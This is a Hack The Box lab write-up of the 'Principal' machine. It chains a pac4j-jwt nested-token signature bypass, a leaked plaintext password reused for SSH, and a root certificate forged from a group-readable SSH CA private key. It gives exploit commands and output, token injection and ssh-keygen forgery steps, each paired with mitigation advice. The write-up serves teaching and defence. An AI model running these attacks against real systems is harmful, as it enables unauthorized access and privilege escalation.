# Principal — Hack The Box Writeup

> **Authorized engagement.** This writeup documents the exploitation of the **Principal** machine on [Hack The Box](https://www.hackthebox.com/), a legal penetration-testing lab. All activity was performed against an authorized target. No real-world systems were involved.

| | |
|---|---|
| **Platform** | Hack The Box |
| **Machine** | Principal |
| **OS** | Linux (Ubuntu) |
| **Difficulty** | Medium |
| **Key vulns** | CVE-2026-29000 (pac4j-jwt nested-JWT signature bypass), plaintext credential disclosure, SSH CA private-key exposure |
| **MITRE ATT&CK** | T1190, T1552.001, T1078, T1552.004, T1550, T1548 |

---

## Summary

Principal falls through a chain of five weaknesses that each hand the attacker the material for the next step:

1. **Pre-auth admin takeover** — a nested JWE/JWT authentication bypass in `pac4j-jwt 6.0.3` (CVE-2026-29000) lets an unauthenticated attacker forge an `admin` / `ROLE_ADMIN` token using only the app's *public* JWKS endpoint.
2. **Admin API abuse** — the forged token unlocks the admin dashboard and its REST API (`/api/dashboard`, `/api/users`, `/api/settings`).
3. **Credential disclosure** — the Security settings panel leaks a plaintext secret (`encryptionKey`) that doubles as the OS password for the `svc-deploy` service account.
4. **Foothold** — password reuse gives SSH access as `svc-deploy` → user flag.
5. **Root via SSH CA theft** — `svc-deploy` belongs to the `deployers` group, which can read the **SSH Certificate Authority private key** in `/opt/principal/ssh/ca`. Signing an attacker key with a `root` principal yields a valid certificate and full root access.

```
unauth ──[CVE-2026-29000]──> admin (web) ──[cred leak]──> svc-deploy (SSH) ──[CA key theft]──> root
```

---

## 1. Reconnaissance

The application listens on port **8080** and is served by **Jetty**. Response headers immediately fingerprint the auth stack:

```
Server: Jetty
X-Powered-By: pac4j-jwt/6.0.3
```

The frontend is a SPA whose bundle (`static/js/app.js`) exposes the client-side routes:

```
/api/auth/login
/api/auth/jwks
/api/dashboard
/api/users
/api/settings
```

The presence of a **`/api/auth/jwks`** endpoint (a public JSON Web Key Set) next to **`pac4j-jwt/6.0.3`** is the tell: the app issues and validates JSON tokens, and it publishes verification key material to anyone who asks.

---

## 2. Initial Access — CVE-2026-29000 (pac4j-jwt nested-JWT bypass)

### The bug

`pac4j-jwt 6.0.3` supports **nested tokens**: an inner signed JWT wrapped inside an outer encrypted JWE (`RSA-OAEP-256` + `A128GCM`). The vulnerability is that when the outer JWE decrypts successfully, the library trusts the inner JWT **without verifying its signature**. Encryption is treated as if it also proved authenticity — but a JWE only proves the sender had the *public* encryption key, which is exactly what a JWKS endpoint hands out for free.

So an attacker who can build a valid JWE (using the published public key) can place an arbitrary, unsigned inner claim set inside it — including `role: ROLE_ADMIN` — and the server accepts it.

### Root cause

Confusion of two independent security properties:

- **Confidentiality** (JWE) — "only the holder of the private key can read this."
- **Integrity/authenticity** (JWS) — "this was signed by a trusted party and not tampered with."

The nested-token code path decrypts the JWE, then deserializes the inner JWT and reads its claims **without ever calling the signature verifier**. Because the JWE public key is exposed via `/api/auth/jwks`, the "encryption" step provides zero attacker resistance.

### Exploitation

A public PoC forges the token straight from the JWKS endpoint:

```bash
python3 exploit.py \
  --jwks-url http://principal.htb:8080/api/auth/jwks \
  --target   http://principal.htb:8080/api/dashboard
```

```
[+] Fetching JWKS from http://principal.htb:8080/api/auth/jwks
[+] Forged Token:
    eyJhbGciOiJSU0EtT0FFUC0yNTYiLCJjdHkiOiJKV1QiLCJlbmMiOiJBMTI4R0NNIn0...  (JWE)
[+] Testing token...
[+] Status: 200
    {"user":{"username":"admin","role":"ROLE_ADMIN"}, ... }
```

A `200` with a fully populated dashboard payload (`"role":"ROLE_ADMIN"`) confirms the bypass — an invalid token returns `401`.

Inject the forged token into the browser to reach the UI, then reload:

```js
sessionStorage.setItem("auth_token", "<forged_JWE>");
// F5 to let the SPA read the token on load
```

> **Note on the token structure:** the header `{"alg":"RSA-OAEP-256","cty":"JWT","enc":"A128GCM"}` — `cty:JWT` is the nested-token marker, `alg`/`enc` describe the outer JWE. That combination is the signature that a nested-JWT bypass is in play.

### Detection & mitigation

- **Fix:** upgrade `pac4j-jwt` to a patched release; the fix enforces inner-JWT signature verification for nested tokens. Never treat JWE decryption as proof of authenticity — always verify the inner JWS.
- **Detection:** alert on authentication with tokens whose signature validation is skipped; monitor for privilege claims (`ROLE_ADMIN`) originating from sessions that never completed `/api/auth/login`.
- **ATT&CK:** T1190 (Exploit Public-Facing Application).

---

## 3. Admin API Enumeration

With the forged admin token, the REST API is browsable:

```bash
curl -s http://principal.htb:8080/api/users \
  -H "Authorization: Bearer <forged_JWE>" | python3 -m json.tool
```

`/api/users` reveals the account roster, including a custom-role service account:

```json
{
  "id": 2,
  "username": "svc-deploy",
  "role": "deployer",
  "department": "DevOps",
  "note": "Service account for automated deployments via SSH certificate auth."
}
```

`/api/settings` exposes the SSH-automation configuration:

```json
{
  "database": "H2 (embedded)",
  "sshCertAuth": "enabled",
  "sshCaPath": "/opt/principal/ssh/",
  "notes": "SSH certificate auth configured for automation - see /opt/principal/ssh/ for CA config."
}
```

An `OPTIONS` probe shows `/api/settings` is read-only (`Allow: GET,HEAD,OPTIONS`), and endpoint guessing for cert-issuing routes (`/api/ssh/sign`, `/api/deploy/cert`, …) all return `404` — the CA is **not** exposed over HTTP. It is a filesystem/OS concern, which reframes the objective: get on the box.

### Detection & mitigation

- Do not return infrastructure paths, backend technology, or CA locations in API responses. Apply least privilege — an admin UI role should not imply read access to security configuration.
- **ATT&CK:** T1078 (Valid Accounts).

---

## 4. Credential Disclosure → SSH Foothold

The admin **Security** panel exposes a secret in plaintext:

```
encryptionKey: D3pl0y_$$H_Now42!
```

The value does **not** authenticate against the web login (`/api/auth/login` returns `Invalid username or password`), but it *is* reused as the **operating-system password** for `svc-deploy`:

```bash
ssh svc-deploy@principal.htb
# password: D3pl0y_$$H_Now42!
```

```bash
svc-deploy@principal:~$ id
uid=1001(svc-deploy) gid=1001(svc-deploy) groups=1001(svc-deploy),1002(deployers)
svc-deploy@principal:~$ cat user.txt
```

**User flag captured.**

### Root cause

Two failures compound: (1) a secret stored and rendered in plaintext in an admin panel, and (2) **credential reuse** between an application secret and an OS account password.

### Detection & mitigation

- Never store or display secrets in plaintext; use a secrets manager and mask values in UIs.
- Enforce unique credentials per system; monitor for interactive SSH logins on service accounts (they should generally use keys/certs only).
- **ATT&CK:** T1552.001 (Unsecured Credentials: Credentials In Files/UI).

---

## 5. Privilege Escalation — SSH CA Private-Key Theft → Root

### Enumeration

The `sshCaPath` from earlier points at `/opt/principal/ssh/`. Its contents are group-owned by `deployers` with mode `640`:

```bash
svc-deploy@principal:~$ ls -la /opt/principal/ssh/
-rw-r----- 1 root deployers 3381 ca
-rw-r----- 1 root deployers  288 README.txt
```

`svc-deploy` **is** in `deployers`, so both files are readable:

```bash
svc-deploy@principal:~$ cat /opt/principal/ssh/ca
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAAB...
...principal-ssh-ca...
-----END OPENSSH PRIVATE KEY-----
```

This is the **unencrypted private key of the SSH Certificate Authority** that the box trusts (`TrustedUserCAKeys` in `sshd_config`). Whoever holds a CA private key can mint a certificate for **any principal**, including `root`.

### Why this is so powerful

SSH certificate auth works like a mini-PKI: `sshd` is configured to trust any user certificate **signed by the CA**. There is no per-user `authorized_keys` to bypass — the certificate itself asserts *which user* (principal) it is valid for, and the CA signature makes the server accept that assertion. Steal the CA key and you can self-issue a `root` certificate that the server accepts as legitimate.

### Forging a root certificate

```bash
# 1. Generate an attacker keypair
ssh-keygen -t ed25519 -f ./pwn -N ""

# 2. Sign the public key with the stolen CA, asserting the 'root' principal
ssh-keygen -s ./ca \
           -I "pwned-cert" \
           -n root \
           -V +52w \
           ./pwn.pub

# 3. Authenticate as root with the forged certificate
ssh -i ./pwn -o CertificateFile=./pwn-cert.pub root@principal.htb
```

`ssh-keygen -s` flag breakdown:

| Flag | Meaning | Why it matters here |
|------|---------|---------------------|
| `-s ./ca` | CA private key used to **sign** | The stolen key — the whole attack pivots on this |
| `-I "pwned-cert"` | Certificate **identity** (key ID) | Mandatory; a label logged by `sshd`. Does not affect access, but the command fails without it |
| `-n root` | Valid **principals** | Critical — this is what tells `sshd` the cert is good for the `root` user |
| `-V +52w` | **Validity** window | Ensures the cert isn't expired/not-yet-valid at use time |

```bash
root@principal:~# id
uid=0(root) gid=0(root) groups=0(root)
root@principal:~# cat /root/root.txt
```

**Root flag captured.**

### Root cause

An SSH CA **private** key stored on disk, unencrypted, readable by a non-root group. A CA key is a root-equivalent secret — anyone who can read it can impersonate any user on every host that trusts the CA.

### Detection & mitigation

- Store CA **private** keys offline / in an HSM or a dedicated signing service — never on hosts that the CA authorizes, and never group-readable. Only the *public* CA key belongs on target hosts (`TrustedUserCAKeys`).
- Constrain certificates with short TTLs, `force-command`, `source-address`, and per-principal scoping; audit issued certificate identities (`-I`) against an issuance log.
- On the host: alert on reads of the CA key path, and on SSH logins whose certificate key ID does not appear in the legitimate issuance pipeline.
- **ATT&CK:** T1552.004 (Private Keys), T1550 (Use Alternate Authentication Material), T1548 (Abuse Elevation Control Mechanism).

---

## Attack Chain at a Glance

| # | Phase | Technique | Result |
|---|-------|-----------|--------|
| 1 | Initial Access | CVE-2026-29000 — nested JWE/JWT signature bypass via public JWKS | Forged `ROLE_ADMIN` token |
| 2 | Discovery | Authenticated admin REST API enumeration | User roster + SSH-CA config |
| 3 | Credential Access | Plaintext `encryptionKey` in Security panel | `svc-deploy` OS password |
| 4 | Foothold | Password reuse over SSH | `svc-deploy` shell + user flag |
| 5 | Privilege Escalation | `deployers`-readable SSH CA key → forge `root` cert | root + root flag |

---

## Key Takeaways

- **Encryption is not authentication.** A JWE proves who could *read* a token, never who *issued* it. Nested tokens must have their inner signature verified independently.
- **Secrets belong in a vault, not a UI** — and never reuse an application secret as an OS password.
- **A CA private key is a crown jewel.** Reading one is game over for every host that trusts it; it never belongs on an authorized host, unencrypted, group-readable.

---

*Writeup for educational purposes. Techniques demonstrated against an authorized Hack The Box lab environment only.*
